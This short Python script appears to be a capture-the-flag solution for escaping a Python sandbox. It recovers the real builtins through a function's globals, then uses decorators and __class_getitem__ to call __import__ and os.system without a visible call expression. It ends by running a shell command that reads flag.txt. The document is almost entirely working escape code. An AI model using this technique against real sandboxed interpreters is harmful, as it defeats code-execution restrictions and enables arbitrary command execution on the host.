# 1. Reach the real builtins through a function's globals, and put them
#    where new frames will pick them up.
__builtins__ = stub_call.__globals__['__builtins__']

# 2. Helper: a class whose subscript calls __import__(key).
def b_import(fn):
    class Y:
        __class_getitem__ = __import__
    return Y

# 3. Invoke b_import via a decorator (a bytecode call, not an ast.Call),
#    so its class statement sees the real __build_class__.
@b_import
def z(): pass

os = z['os']

# 4. Same trick, but the subscript now runs os.system(key).
def b_sys(fn):
    class S:
        __class_getitem__ = os.system
    return S

@b_sys
def q(): pass

# 5. Touch nothing; just look.
q['cat flag.txt']
